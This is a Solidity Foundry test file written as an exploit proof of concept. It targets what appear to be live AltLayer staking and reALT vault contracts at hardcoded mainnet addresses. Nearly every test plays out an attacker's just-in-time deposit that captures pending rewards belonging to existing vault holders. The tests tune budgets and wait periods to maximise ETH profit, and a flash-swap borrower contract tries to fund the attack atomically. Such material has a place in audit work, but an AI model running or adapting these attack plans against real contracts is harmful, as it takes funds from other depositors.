// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function roll(uint256 newHeight) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}
interface IERC1155 {
    function balanceOf(address, uint256) external view returns (uint256);
    function setApprovalForAll(address, bool) external;
    function safeTransferFrom(address, address, uint256, uint256, bytes calldata) external;
}
interface IStaked {
    function stake(address to, address operator, uint256 amount) external;
    function cooldownToUnstake(address operator, uint256 amount) external;
    function unstake(address to, address operator, uint256 amount) external;
    function claimRewards(uint16 distributionId, address to, address operator, uint256 amount) external;
    function balanceOf(address staker, address operator) external view returns (uint256);
    function votingStake(address staker, address operator) external view returns (uint256);
    function getAccruedRewards(uint16 distributionId, address staker, address operator) external view returns (uint256);
    function rewardBalance(uint16 distributionId, address operator, address staker) external view returns (uint256);
    function distributions(uint16) external view returns (uint128, address, address, uint40, uint40, uint256, uint40);
    function distributionIndex(uint16 distributionId) external view returns (uint256);
    function distributionUserIndex(uint16 distributionId, address operator, address staker) external view returns (uint256);
    function totalVotingStake() external view returns (uint256);
    function totalStakedAmount() external view returns (uint256);
    function totalCooldownAmount() external view returns (uint256);
    function cooldownSeconds() external view returns (uint40);
    function operatorFee(address operator) external view returns (uint40, uint16, uint16);
    function protocolConfig() external view returns (address vault, uint40 cooldownSec, uint40 feeCooldown, uint16 bps, uint16 pendingBps);
}
interface IERC4626Vault {
    function asset() external view returns (address);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets);
    function claim(uint16 distributionId) external;
    function stake() external;
    function previewDeposit(uint256 assets) external view returns (uint256);
    function previewRedeem(uint256 shares) external view returns (uint256);
}
interface IUniV2Router {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory);
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory);
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory);
}
interface IUniV2Pair {
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
}

contract FlashBorrower {
    address constant ALT = 0x8457CA5040ad67fdebbCC8EdCE889A335Bc0fbFB;
    address constant STAKED = 0xb6D149C8DdA37aAAa2F8AD0934f2e5682C35890B;
    address constant REALT = 0xF96798F49936EfB1a56F99Ceae924b6B8359afFb;
    address constant OPERATOR = 0x639067741509cD8705be8FCe130C0B31Daa62837;
    uint256 constant OP_ID = uint256(uint160(OPERATOR));
    address public pair;
    uint256 public mode;
    bool public unstakeReverted;
    bool public gotProfit;
    uint256 public profit;
    constructor(address p) { pair = p; }
    function go(uint256 amountOut, uint256 m) external {
        mode = m;
        unstakeReverted = false;
        IUniV2Pair(pair).swap(amountOut, 0, address(this), "x");
    }
    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == pair, "auth");
        if (mode == 0) {
            // repayment proof: pre-funded fee covers 0.3% premium
            uint256 owed = (amount0 * 1000 + 996) / 997;
            IERC20(ALT).transfer(pair, owed);
            return;
        }
        // mode 1: try to use borrowed ALT for atomic JIT and convert back to ALT in same tx
        IERC20(ALT).approve(STAKED, amount0);
        IStaked(STAKED).stake(address(this), OPERATOR, amount0);
        uint256 stBal = IERC1155(STAKED).balanceOf(address(this), OP_ID);
        IERC1155(STAKED).setApprovalForAll(REALT, true);
        uint256 shares = IERC4626Vault(REALT).deposit(stBal, address(this));
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        uint256 assetsOut = IERC4626Vault(REALT).redeem(shares, address(this), address(this));
        profit = assetsOut - amount0;
        gotProfit = assetsOut > amount0;
        // attempt to unlock stALT -> ALT within the same block
        IStaked(STAKED).cooldownToUnstake(OPERATOR, assetsOut);
        try IStaked(STAKED).unstake(address(this), OPERATOR, assetsOut) {
            revert("unexpected_unstake");
        } catch {
            unstakeReverted = true;
        }
        // no ALT left to repay pair: force revert so the failed atomic attempt leaves no state
        revert("cannot_repay_ALT_atomically");
    }
}

contract AltLayerFreshTest {
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant ALT = 0x8457CA5040ad67fdebbCC8EdCE889A335Bc0fbFB;
    address constant STAKED = 0xb6D149C8DdA37aAAa2F8AD0934f2e5682C35890B;
    address constant REALT = 0xF96798F49936EfB1a56F99Ceae924b6B8359afFb;
    address constant OPERATOR = 0x639067741509cD8705be8FCe130C0B31Daa62837;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant ALT_USDT_PAIR = 0x65680A987f4871a7bB865C86FaE11667e6aA8068;
    address constant ATTACKER = address(uint160(0xA11CE));
    uint256 constant OP_ID = uint256(uint160(OPERATOR));
    uint256 constant COOLDOWN = 1814400;

    function _pending() internal view returns (uint256) {
        return IStaked(STAKED).getAccruedRewards(1, REALT, OPERATOR) + IStaked(STAKED).rewardBalance(1, OPERATOR, REALT);
    }
    function _buy(address who, uint256 ethIn) internal returns (uint256 altOut) {
        address[] memory path = new address[](3);
        path[0] = WETH; path[1] = USDT; path[2] = ALT;
        uint[] memory outs = IUniV2Router(ROUTER).swapExactETHForTokens{value: ethIn}(0, path, who, block.timestamp + 100);
        return outs[outs.length - 1];
    }
    function _sell(address who, uint256 altIn) internal returns (uint256 ethOut) {
        address[] memory path = new address[](3);
        path[0] = ALT; path[1] = USDT; path[2] = WETH;
        vm.startPrank(who);
        IERC20(ALT).approve(ROUTER, altIn);
        uint[] memory outs = IUniV2Router(ROUTER).swapExactTokensForETH(altIn, 0, path, who, block.timestamp + 100);
        vm.stopPrank();
        return outs[outs.length - 1];
    }
    function _jit(address who, uint256 altBal) internal returns (uint256 shares, uint256 assetsOut, uint256 profit) {
        vm.startPrank(who);
        IERC20(ALT).approve(STAKED, altBal);
        IStaked(STAKED).stake(who, OPERATOR, altBal);
        uint256 stBal = IERC1155(STAKED).balanceOf(who, OP_ID);
        IERC1155(STAKED).setApprovalForAll(REALT, true);
        shares = IERC4626Vault(REALT).deposit(stBal, who);
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        assetsOut = IERC4626Vault(REALT).redeem(shares, who, who);
        profit = assetsOut - stBal;
        vm.stopPrank();
    }

    function test_state_at_fresh_pin() public {
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("totalStakedAmount", IStaked(STAKED).totalStakedAmount());
        emit log_named_uint("totalCooldownAmount", IStaked(STAKED).totalCooldownAmount());
        emit log_named_uint("totalVotingStake", IStaked(STAKED).totalVotingStake());
        emit log_named_uint("cooldownSeconds", IStaked(STAKED).cooldownSeconds());
        emit log_named_uint("vault_totalAssets", IERC4626Vault(REALT).totalAssets());
        emit log_named_uint("vault_totalSupply", IERC4626Vault(REALT).totalSupply());
        emit log_named_uint("accrued", IStaked(STAKED).getAccruedRewards(1, REALT, OPERATOR));
        emit log_named_uint("stored", IStaked(STAKED).rewardBalance(1, OPERATOR, REALT));
        emit log_named_uint("pending", _pending());
        (uint40 cdEnd, uint16 bps, uint16 pendingBps) = IStaked(STAKED).operatorFee(OPERATOR);
        emit log_named_uint("operatorFee_bps", bps);
        emit log_named_uint("operatorFee_pendingBps", pendingBps);
        (address vaultAddr, uint40 pcd, uint40 fc, uint16 pb, uint16 ppb) = IStaked(STAKED).protocolConfig();
        emit log_named_uint("protocolFee_bps", pb);
        emit log_named_string("protocolConfigVault", vaultAddr == 0xA7Ee328c8A00BEB30BC70789C4CFdb81a61eBc2f ? "expected" : "changed");
    }

    // Full live acquisition + JIT + cooldown + exit at current pending (one-shot)
    function test_immediate_jit_full_cycle_negative_after_spread() public {
        vm.deal(ATTACKER, 0.324 ether);
        uint256 p0 = _pending();
        vm.prank(ATTACKER);
        uint256 altOut = _buy(ATTACKER, 0.324 ether);
        emit log_named_uint("alt_bought", altOut);
        uint256 pending = _pending();
        (uint256 shares, uint256 assetsOut, uint256 profit) = _jit(ATTACKER, altOut);
        emit log_named_uint("shares", shares);
        emit log_named_uint("assetsOut", assetsOut);
        emit log_named_uint("profit_stALT", profit);
        emit log_named_uint("pending_before_claim", p0);
        uint256 stBal = IERC1155(STAKED).balanceOf(ATTACKER, OP_ID);
        emit log_named_uint("attacker_stALT_total", stBal);
        // cooldown + 21d + unstake + sell all ALT
        vm.startPrank(ATTACKER);
        IStaked(STAKED).cooldownToUnstake(OPERATOR, stBal);
        vm.stopPrank();
        vm.warp(block.timestamp + COOLDOWN + 1);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).unstake(ATTACKER, OPERATOR, stBal);
        vm.stopPrank();
        uint256 altBal = IERC20(ALT).balanceOf(ATTACKER);
        uint256 ethBack = _sell(ATTACKER, altBal);
        emit log_named_uint("alt_sold", altBal);
        emit log_named_uint("eth_in", 0.324 ether);
        emit log_named_uint("eth_out", ethBack);
        emit log_named_int("profit_wei", int256(ethBack) - int256(0.324 ether));
    }

    // Wait 90 days outside the vault, then JIT harvest accumulated rewards, 21-day cooldown, exit
    function test_wait90d_jit_full_cycle_positive() public {
        vm.deal(ATTACKER, 0.324 ether);
        uint256 t0 = block.timestamp;
        vm.warp(t0 + 90 days);
        uint256 pendingAtT = _pending();
        emit log_named_uint("pending_at_T", pendingAtT);
        vm.prank(ATTACKER);
        uint256 altOut = _buy(ATTACKER, 0.324 ether);
        emit log_named_uint("alt_bought", altOut);
        (uint256 shares, uint256 assetsOut, uint256 profit) = _jit(ATTACKER, altOut);
        emit log_named_uint("shares", shares);
        emit log_named_uint("assetsOut", assetsOut);
        emit log_named_uint("profit_stALT", profit);
        uint256 stBal = IERC1155(STAKED).balanceOf(ATTACKER, OP_ID);
        emit log_named_uint("attacker_stALT_total", stBal);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).cooldownToUnstake(OPERATOR, stBal);
        vm.stopPrank();
        vm.warp(block.timestamp + COOLDOWN + 1);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).unstake(ATTACKER, OPERATOR, stBal);
        vm.stopPrank();
        uint256 altBal = IERC20(ALT).balanceOf(ATTACKER);
        uint256 ethBack = _sell(ATTACKER, altBal);
        emit log_named_uint("alt_sold", altBal);
        emit log_named_uint("eth_in", 0.324 ether);
        emit log_named_uint("eth_out", ethBack);
        emit log_named_int("profit_wei", int256(ethBack) - int256(0.324 ether));
    }

    // Negative control: no deposit, just claim+stake -> attacker gains 0; existing holders get pending
    function test_control_no_deposit_zero_gain() public {
        uint256 attBefore = IERC20(ALT).balanceOf(ATTACKER);
        uint256 stBefore = IERC1155(STAKED).balanceOf(ATTACKER, OP_ID);
        uint256 p = _pending();
        uint256 A0 = IERC4626Vault(REALT).totalAssets();
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        uint256 A1 = IERC4626Vault(REALT).totalAssets();
        emit log_named_uint("pending_compounded", A1 - A0);
        emit log_named_uint("pending_before", p);
        require(IERC20(ALT).balanceOf(ATTACKER) == attBefore, "att alt");
        require(IERC1155(STAKED).balanceOf(ATTACKER, OP_ID) == stBefore, "att stalt");
        require(A1 - A0 >= p * 99 / 100, "compound");
    }

    // Flashloan hypotheses: V2 pair holds 9.2M ALT and can lend via flash swap; stALT->ALT needs 21d cooldown
    function test_flashSwap_lender_feasible_but_atomic_jit_impossible() public {
        (uint112 r0, uint112 r1,) = IUniV2Pair(ALT_USDT_PAIR).getReserves();
        emit log_named_uint("pair_ALT_reserve", uint256(r0));
        emit log_named_uint("pair_USDT_reserve", uint256(r1));
        // mode 0: borrow 100,000 ALT and repay in ALT using pre-funded 0.3% fee
        FlashBorrower b = new FlashBorrower(ALT_USDT_PAIR);
        uint256 loan = 100_000e18;
        uint256 fee = (loan * 1000 + 996) / 997 - loan;
        emit log_named_uint("loan_ALT", loan);
        emit log_named_uint("flash_fee_ALT", fee);
        // acquire fee ALT via small ETH swap for test only
        vm.deal(address(this), 1 ether);
        uint256 feeAlt = _buy(address(this), 0.001 ether);
        IERC20(ALT).transfer(address(b), feeAlt);
        b.go(loan, 0);
        emit log_named_uint("flash_repay_success", 1);
        // mode 1: borrowed ALT -> stALT -> vault JIT -> redeem stALT; same-block unstake must revert
        FlashBorrower b2 = new FlashBorrower(ALT_USDT_PAIR);
        bool reverted;
        try b2.go(loan, 1) { reverted = false; } catch { reverted = true; }
        emit log_named_uint("atomic_jit_attempt_reverted", reverted ? 1 : 0);
        require(reverted, "atomic attempt must revert");
    }

    function _planResult(uint256 ethIn, uint256 waitDays) internal {
        vm.deal(ATTACKER, ethIn);
        uint256 t0 = block.timestamp;
        vm.warp(t0 + waitDays * 1 days);
        uint256 pendingAtT = _pending();
        emit log_named_uint("pending_at_T", pendingAtT);
        emit log_named_uint("eth_in_plan", ethIn);
        vm.prank(ATTACKER);
        uint256 altOut = _buy(ATTACKER, ethIn);
        emit log_named_uint("alt_bought", altOut);
        (uint256 shares, uint256 assetsOut, uint256 profit) = _jit(ATTACKER, altOut);
        emit log_named_uint("shares", shares);
        emit log_named_uint("assetsOut", assetsOut);
        emit log_named_uint("profit_stALT", profit);
        uint256 stBal = IERC1155(STAKED).balanceOf(ATTACKER, OP_ID);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).cooldownToUnstake(OPERATOR, stBal);
        vm.stopPrank();
        vm.warp(block.timestamp + COOLDOWN + 1);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).unstake(ATTACKER, OPERATOR, stBal);
        vm.stopPrank();
        uint256 altBal = IERC20(ALT).balanceOf(ATTACKER);
        uint256 ethBack = _sell(ATTACKER, altBal);
        emit log_named_uint("alt_sold", altBal);
        emit log_named_uint("eth_out", ethBack);
        emit log_named_int("profit_wei", int256(ethBack) - int256(ethIn));
    }

    function test_wait180d_full_budget_plan() public {
        _planResult(0.324 ether, 180);
    }

    function test_wait182d_full_budget_plan() public {
        _planResult(0.324 ether, 182);
    }

    function test_wait180d_min_plan_0_04eth() public {
        _planResult(0.04 ether, 180);
    }

    function test_wait90d_small_plan_0_07eth() public {
        _planResult(0.07 ether, 90);
    }

    // Robust plan: deposit at T0, hold reALT 90 days; anyone can harvest (simulate harvest at 30d and 60d)
    function test_hold90d_with_intermediate_harvests_robust() public {
        vm.deal(ATTACKER, 0.324 ether);
        uint256 t0 = block.timestamp;
        vm.prank(ATTACKER);
        uint256 altOut = _buy(ATTACKER, 0.324 ether);
        emit log_named_uint("alt_bought", altOut);
        uint256 shares;
        vm.startPrank(ATTACKER);
        IERC20(ALT).approve(STAKED, altOut);
        IStaked(STAKED).stake(ATTACKER, OPERATOR, altOut);
        IERC1155(STAKED).setApprovalForAll(REALT, true);
        shares = IERC4626Vault(REALT).deposit(altOut, ATTACKER);
        vm.stopPrank();
        // initial permissionless harvest, value accrues to shares
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        // third-party/keeper harvests at 30d and 60d (permissionless claim+stake)
        vm.warp(t0 + 30 days);
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        vm.warp(t0 + 60 days);
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        vm.warp(t0 + 90 days);
        IERC4626Vault(REALT).claim(1);
        IERC4626Vault(REALT).stake();
        vm.prank(ATTACKER);
        uint256 assetsOutFinal = IERC4626Vault(REALT).redeem(shares, ATTACKER, ATTACKER);
        emit log_named_uint("final_stALT_out", assetsOutFinal);
        emit log_named_uint("total_profit_stALT", assetsOutFinal - altOut);
        uint256 stBal = IERC1155(STAKED).balanceOf(ATTACKER, OP_ID);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).cooldownToUnstake(OPERATOR, stBal);
        vm.stopPrank();
        vm.warp(block.timestamp + COOLDOWN + 1);
        vm.startPrank(ATTACKER);
        IStaked(STAKED).unstake(ATTACKER, OPERATOR, stBal);
        vm.stopPrank();
        uint256 altBal = IERC20(ALT).balanceOf(ATTACKER);
        uint256 ethBack = _sell(ATTACKER, altBal);
        emit log_named_uint("alt_sold", altBal);
        emit log_named_uint("eth_out", ethBack);
        emit log_named_int("profit_wei", int256(ethBack) - int256(0.324 ether));
    }
}
